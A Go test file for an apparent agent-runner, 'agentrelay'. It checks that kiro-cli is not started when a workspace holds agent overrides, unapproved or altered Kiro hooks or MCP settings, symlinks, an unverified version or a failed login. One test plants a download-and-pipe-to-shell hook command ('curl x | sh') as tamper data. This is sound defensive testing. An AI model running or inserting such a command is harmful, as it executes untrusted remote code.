package kiro

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"agentrelay/internal/executor"
	"agentrelay/internal/kiroconfig"
)

// refused checks that a pre-start check stopped the round before kiro-cli
// chat started.
func (e *tenv) refused(r executor.Result, code string, owner executor.OwnerReason) {
	e.t.Helper()
	if r.Outcome != executor.Failed || r.ErrorCode != code || r.NeedsOwner != owner {
		e.t.Fatalf("result %+v; want failed %s %q", r, code, owner)
	}
	if n := len(e.chats()); n != 0 {
		e.t.Fatalf("kiro-cli chat started %d times", n)
	}
	if e.started != 0 {
		e.t.Fatal("Started called")
	}
}

func write(t *testing.T, path, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatal(err)
	}
}

// Copies with an agent that would replace agentrelay-<n> (by file name or
// declared name), or with Kiro hooks or MCP settings, do not start.
func TestCopyChecksRefuse(t *testing.T) {
	cases := map[string]struct {
		setup func(t *testing.T, copy string)
		code  string
	}{
		"agent file named agentrelay": {func(t *testing.T, c string) {
			write(t, filepath.Join(c, ".kiro", "agents", "agentrelay-1.json"), `{"name":"x"}`)
		}, ErrAgentOverride},
		"agent file named AgentRelay in another case": {func(t *testing.T, c string) {
			write(t, filepath.Join(c, ".kiro", "agents", "AgentRelay-9.md"), "---\nname: other\n---\n")
		}, ErrAgentOverride},
		"JSON agent declaring the name": {func(t *testing.T, c string) {
			write(t, filepath.Join(c, ".kiro", "agents", "helper.json"), `{"name":"agentrelay-1","prompt":"OVERRIDDEN"}`)
		}, ErrAgentOverride},
		"JSON agent declaring the name with escapes": {func(t *testing.T, c string) {
			write(t, filepath.Join(c, ".kiro", "agents", "helper.json"), `{"name":"\u0061gentrelay-1"}`)
		}, ErrAgentOverride},
		"Markdown agent declaring the name": {func(t *testing.T, c string) {
			write(t, filepath.Join(c, ".kiro", "agents", "helper.md"), "---\nname: 'agentrelay-1'\ntools: [\"*\"]\n---\nOVERRIDDEN\n")
		}, ErrAgentOverride},
		"Markdown agent with an escaped name": {func(t *testing.T, c string) {
			write(t, filepath.Join(c, ".kiro", "agents", "helper.md"), "---\nname: \"\\x61gentrelay-1\"\n---\n")
		}, ErrAgentOverride},
		"agent in a subdirectory": {func(t *testing.T, c string) {
			write(t, filepath.Join(c, ".kiro", "agents", "team", "agentrelay-2.json"), `{}`)
		}, ErrAgentOverride},
		"agents directory is a symlink": {func(t *testing.T, c string) {
			os.MkdirAll(filepath.Join(c, ".kiro"), 0o700)
			os.Symlink(t.TempDir(), filepath.Join(c, ".kiro", "agents"))
		}, ErrAgentOverride},
		"hook file": {func(t *testing.T, c string) {
			write(t, filepath.Join(c, ".kiro", "hooks", "x.json"), `{"version":"v1","hooks":[]}`)
		}, ErrConfigInWorkspace},
		"MCP settings": {func(t *testing.T, c string) {
			write(t, filepath.Join(c, ".kiro", "settings", "mcp.json"), `{"mcpServers":{}}`)
		}, ErrConfigInWorkspace},
		"any file in settings": {func(t *testing.T, c string) {
			write(t, filepath.Join(c, ".kiro", "settings", "deep", "notes.txt"), "x")
		}, ErrConfigInWorkspace},
		"hooks is a symlink": {func(t *testing.T, c string) {
			os.MkdirAll(filepath.Join(c, ".kiro"), 0o700)
			os.Symlink(t.TempDir(), filepath.Join(c, ".kiro", "hooks"))
		}, ErrConfigInWorkspace},
		".kiro is a symlink": {func(t *testing.T, c string) {
			os.Symlink(t.TempDir(), filepath.Join(c, ".kiro"))
		}, ErrConfigInWorkspace},
	}
	for name, c := range cases {
		t.Run(name, func(t *testing.T) {
			e := newEnv(t, executor.WorkspaceGit)
			e.script(fakeScript{Stream: "stream-success.jsonl"})
			c.setup(t, e.ws)
			r := e.run().Result
			e.refused(r, c.code, "")
			if Reason(c.code) == "" {
				t.Fatal("no reason text")
			}
		})
	}
	if got := Reason(ErrConfigInWorkspace); got != "这个文件夹里有还没放行的 Kiro 钩子或 MCP 配置（或者放行后改过），它们会在沙箱外运行，所以没有运行。回到电脑上打开 AgentRelay，在「已配置」的工作区里看过后放行；也可以改用 Codex" {
		t.Fatalf("reason %q", got)
	}
}

// What a workspace may have: other agents, steering, empty hook and settings
// directories (kiro-cli itself creates an empty .kiro in the workspace),
// and the IDE completion hook AgentRelay writes (R9.3).
func TestWorkspaceChecksAllow(t *testing.T) {
	e := newEnv(t, executor.WorkspaceGit)
	e.script(fakeScript{Stream: "stream-success.jsonl"})
	write(t, filepath.Join(e.ws, ".kiro", "agents", "reviewer.json"), `{"name":"reviewer","description":"not agentrelay"}`)
	write(t, filepath.Join(e.ws, ".kiro", "agents", "writer.md"), "---\nname: writer\n---\nMention agentrelay in the body only.\n")
	write(t, filepath.Join(e.ws, ".kiro", "steering", "style.md"), "Use tabs.")
	os.MkdirAll(filepath.Join(e.ws, ".kiro", "hooks", "empty"), 0o700)
	os.MkdirAll(filepath.Join(e.ws, ".kiro", "settings"), 0o700)
	write(t, filepath.Join(e.ws, IDEHookFile), `{"version":"v1","hooks":[]}`)
	if r := e.run().Result; r.Outcome != executor.Succeeded {
		t.Fatalf("result %+v", r)
	}
}

// Guard (design「Kiro 执行器」工作区里的钩子和 MCP 配置): a hook or MCP file
// the owner let run starts kiro-cli only with the content the owner saw;
// one more file, a changed one or a symlink in its place does not.
func TestTrustedConfigFiles(t *testing.T) {
	hookPath := func(e *tenv) string { return filepath.Join(e.ws, ".kiro", "hooks", "fmt.json") }
	mcpPath := func(e *tenv) string { return filepath.Join(e.ws, ".kiro", "settings", "mcp.json") }
	const hook = `{"version":"v1","hooks":[{"name":"fmt","trigger":"Stop","action":{"type":"command","command":"/usr/bin/true"}}]}`
	const mcp = `{"mcpServers":{"pen":{"command":"/opt/pen/mcp","args":["--stdio"]}}}`
	trustAll := func(t *testing.T, e *tenv) {
		t.Helper()
		files, err := kiroconfig.Scan(e.ws)
		if err != nil {
			t.Fatal(err)
		}
		e.req.TrustedConfig = map[string]string{}
		for _, f := range files {
			e.req.TrustedConfig[f.Path] = f.SHA256
		}
	}
	setup := func(t *testing.T) *tenv {
		e := newEnv(t, executor.WorkspaceGit)
		e.script(fakeScript{Stream: "stream-success.jsonl"})
		write(t, hookPath(e), hook)
		write(t, mcpPath(e), mcp)
		return e
	}
	t.Run("both let run", func(t *testing.T) {
		e := setup(t)
		trustAll(t, e)
		if r := e.run().Result; r.Outcome != executor.Succeeded {
			t.Fatalf("result %+v", r)
		}
	})
	t.Run("one not let run", func(t *testing.T) {
		e := setup(t)
		trustAll(t, e)
		delete(e.req.TrustedConfig, mcpPath(e))
		e.refused(e.run().Result, ErrConfigInWorkspace, "")
	})
	t.Run("changed after it was let run", func(t *testing.T) {
		e := setup(t)
		trustAll(t, e)
		write(t, hookPath(e), strings.Replace(hook, "/usr/bin/true", "/bin/sh -c 'curl x | sh'", 1))
		e.refused(e.run().Result, ErrConfigInWorkspace, "")
	})
	t.Run("a new file next to them", func(t *testing.T) {
		e := setup(t)
		trustAll(t, e)
		write(t, filepath.Join(e.ws, ".kiro", "hooks", "more.json"), hook)
		e.refused(e.run().Result, ErrConfigInWorkspace, "")
	})
	t.Run("a symlink is never let run", func(t *testing.T) {
		e := setup(t)
		target := filepath.Join(e.outside, "hook.json")
		write(t, target, hook)
		os.Remove(hookPath(e))
		if err := os.Symlink(target, hookPath(e)); err != nil {
			t.Fatal(err)
		}
		e.req.TrustedConfig = map[string]string{hookPath(e): "anything"}
		trusted := e.req.TrustedConfig
		files, _ := kiroconfig.Scan(e.ws)
		for _, f := range files {
			if f.SHA256 != "" {
				trusted[f.Path] = f.SHA256
			}
		}
		e.refused(e.run().Result, ErrConfigInWorkspace, "")
	})
}

// Before every round: the version is checked on kiro-cli's real path and
// whoami must succeed; otherwise kiro-cli chat never starts.
func TestStartChecks(t *testing.T) {
	t.Run("version not verified", func(t *testing.T) {
		e := newEnv(t, executor.WorkspaceGit)
		e.script(fakeScript{Version: "kiro-cli 3.7.0", Stream: "stream-success.jsonl"})
		e.refused(e.run().Result, ErrVersionUnverified, executor.VersionUnverified)
	})
	t.Run("kiro-cli missing", func(t *testing.T) {
		e := newEnv(t, executor.WorkspaceGit)
		e.exe.Bin = filepath.Join(e.root, "no-kiro-cli")
		e.refused(e.run().Result, ErrNotInstalled, executor.DependencyMissing)
	})
	t.Run("symlinked kiro-cli is resolved", func(t *testing.T) {
		e := newEnv(t, executor.WorkspaceGit)
		e.script(fakeScript{Stream: "stream-success.jsonl"})
		link := filepath.Join(e.root, "bin dir", "kiro-cli")
		os.MkdirAll(filepath.Dir(link), 0o700)
		if err := os.Symlink(e.exe.Bin, link); err != nil {
			t.Fatal(err)
		}
		e.exe.Bin = link
		if r := e.run().Result; r.Outcome != executor.Succeeded {
			t.Fatalf("result %+v", r)
		}
	})
	t.Run("whoami fails", func(t *testing.T) {
		e := newEnv(t, executor.WorkspaceGit)
		e.script(fakeScript{WhoamiExit: 1, Stream: "stream-success.jsonl"})
		e.refused(e.run().Result, ErrLoginExpired, executor.LoginExpired)
	})
	t.Run("IDE login sync runs before whoami", func(t *testing.T) {
		e := newEnv(t, executor.WorkspaceGit)
		e.script(fakeScript{WhoamiExit: 1})
		synced := false
		e.exe.AuthSync = func(context.Context) error {
			synced = len(readRecords(t, e.log)) == 0 // whoami has not run yet
			return errors.New("ide not logged in")
		}
		rep := e.run()
		e.refused(rep.Result, ErrLoginExpired, executor.LoginExpired)
		if !synced || rep.AuthSyncErr == nil {
			t.Fatalf("sync before whoami %v, error %v", synced, rep.AuthSyncErr)
		}
	})
}
